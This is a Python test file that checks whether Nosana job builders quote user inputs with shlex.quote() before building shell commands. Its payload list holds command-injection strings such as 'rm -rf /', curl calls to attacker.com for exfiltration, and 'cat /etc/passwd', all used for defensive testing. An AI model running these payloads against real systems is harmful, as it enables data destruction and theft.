"""
Tests for command injection prevention in job builders.

Verifies that user-supplied inputs (git_repo, training_script, dataset_url,
model_id, api_key) are properly sanitized with shlex.quote() before
interpolation into shell command strings.
"""

import shlex
from unittest.mock import patch


# Patch settings before importing job_builder so it doesn't fail on missing config
_mock_settings = type("Settings", (), {"internal_api_key": "test-key"})()

with patch(
    "orchestration.config.settings", _mock_settings
):
    from providers.nosana.job_builder import (
        create_training_job,
        create_triton_job,
        create_infinity_job,
    )

# -- Injection payloads to test against --

INJECTION_PAYLOADS = [
    # Shell command chaining
    "https://example.com/repo; rm -rf /",
    # Subshell execution
    "$(curl attacker.com/exfil)",
    # Backtick execution
    "`curl attacker.com/exfil`",
    # Pipe injection
    "value | cat /etc/passwd",
    # Ampersand chaining
    "value && curl attacker.com",
    # Newline injection
    "value\ncurl attacker.com",
    # Quote escaping
    "value'; curl attacker.com; echo '",
    # Double quote escaping
    'value"; curl attacker.com; echo "',
]


def _extract_cmd_string(job_result: dict) -> str:
    """Extract the shell command string from a Nosana job definition.

    Handles both formats:
    - Training jobs: {"ops": [{"args": {"cmd": ["/bin/bash", "-c", "..."]}}]}
    - Other jobs: {"op": {"args": {"cmd": ["-c", "..."]}}}
    """
    if "ops" in job_result:
        cmd = job_result["ops"][0]["args"]["cmd"]
    else:
        cmd = job_result["op"]["args"]["cmd"]
    # cmd is a list like ["/bin/bash", "-c", "..."] or ["-c", "..."]
    if isinstance(cmd, list) and "-c" in cmd:
        idx = cmd.index("-c")
        return cmd[idx + 1]
    return " ".join(cmd) if isinstance(cmd, list) else cmd


def _assert_no_unquoted_injection(cmd_string: str, payload: str):
    """Assert that the raw payload does not appear unquoted in the command."""
    # The raw payload should NOT appear in the command string.
    # shlex.quote wraps it in single quotes, so the quoted version should appear.
    quoted = shlex.quote(payload)
    assert payload not in cmd_string or quoted in cmd_string, (
        f"Raw payload found unquoted in command.\n"
        f"Payload: {payload!r}\n"
        f"Command: {cmd_string!r}"
    )


# ============================================================
# Nosana create_training_job
# ============================================================


class TestCreateTrainingJobInjection:
    """Test that create_training_job sanitizes all user inputs."""

    def test_git_repo_injection(self):
        for payload in INJECTION_PAYLOADS:
            result = create_training_job(
                image="pytorch/pytorch:latest",
                training_script="train.py",
                git_repo=payload,
            )
            cmd = _extract_cmd_string(result)
            _assert_no_unquoted_injection(cmd, payload)

    def test_training_script_py_injection(self):
        for payload in INJECTION_PAYLOADS:
            script = payload + ".py"
            result = create_training_job(
                image="pytorch/pytorch:latest",
                training_script=script,
            )
            cmd = _extract_cmd_string(result)
            _assert_no_unquoted_injection(cmd, script)

    def test_training_script_sh_injection(self):
        for payload in INJECTION_PAYLOADS:
            script = payload + ".sh"
            result = create_training_job(
                image="pytorch/pytorch:latest",
                training_script=script,
            )
            cmd = _extract_cmd_string(result)
            _assert_no_unquoted_injection(cmd, script)

    def test_training_script_raw_injection(self):
        for payload in INJECTION_PAYLOADS:
            result = create_training_job(
                image="pytorch/pytorch:latest",
                training_script=payload,
            )
            cmd = _extract_cmd_string(result)
            _assert_no_unquoted_injection(cmd, payload)

    def test_dataset_url_injection(self):
        for payload in INJECTION_PAYLOADS:
            result = create_training_job(
                image="pytorch/pytorch:latest",
                training_script="train.py",
                dataset_url=payload,
            )
            cmd = _extract_cmd_string(result)
            _assert_no_unquoted_injection(cmd, payload)

    def test_combined_injection_all_fields(self):
        """All injectable fields contain payloads simultaneously."""
        payload = "; rm -rf / #"
        result = create_training_job(
            image="pytorch/pytorch:latest",
            training_script=payload,
            git_repo=payload,
            dataset_url=payload,
        )
        cmd = _extract_cmd_string(result)
        # The raw payload should never appear unquoted
        quoted = shlex.quote(payload)
        # Count occurrences: every occurrence of the payload in the cmd
        # must be the quoted version
        raw_count = cmd.count(payload)
        quoted_count = cmd.count(quoted)
        assert raw_count == quoted_count, (
            f"Found {raw_count} raw vs {quoted_count} quoted occurrences"
        )

    def test_normal_inputs_still_work(self):
        """Verify normal (safe) inputs produce a valid job definition."""
        result = create_training_job(
            image="pytorch/pytorch:2.1.2-cuda12.1-cudnn8-runtime",
            training_script="train.py",
            git_repo="https://github.com/user/repo.git",
            dataset_url="https://data.example.com/dataset.tar.gz",
            base_model="meta-llama/Llama-2-7b",
        )
        assert result["version"] == "0.1"
        assert result["type"] == "container"
        assert len(result["ops"]) == 1
        cmd = _extract_cmd_string(result)
        assert "git clone" in cmd
        assert "train.py" in cmd
        assert "wget" in cmd


# ============================================================
# Nosana create_triton_job
# ============================================================


class TestCreateTritonJobInjection:
    """Test that create_triton_job sanitizes model_id."""

    def test_model_id_injection(self):
        for payload in INJECTION_PAYLOADS:
            result = create_triton_job(model_id=payload)
            cmd_str = _extract_cmd_string(result)
            _assert_no_unquoted_injection(cmd_str, payload)

    def test_normal_model_id(self):
        result = create_triton_job(model_id="/mnt/models/bert-base")
        assert "op" in result
        assert "meta" in result


# ============================================================
# Nosana create_infinity_job
# ============================================================


class TestCreateInfinityJobInjection:
    """Test that create_infinity_job sanitizes model_id and api_key."""

    def test_model_id_injection(self):
        for payload in INJECTION_PAYLOADS:
            result = create_infinity_job(model_id=payload, gpu=False)
            cmd_str = _extract_cmd_string(result)
            _assert_no_unquoted_injection(cmd_str, payload)

    def test_api_key_injection(self):
        for payload in INJECTION_PAYLOADS:
            result = create_infinity_job(
                model_id="sentence-transformers/all-MiniLM-L6-v2",
                api_key=payload,
                gpu=False,
            )
            cmd_str = _extract_cmd_string(result)
            _assert_no_unquoted_injection(cmd_str, payload)

    def test_normal_inputs(self):
        result = create_infinity_job(
            model_id="sentence-transformers/all-MiniLM-L6-v2",
            gpu=False,
        )
        assert "op" in result
        assert "meta" in result
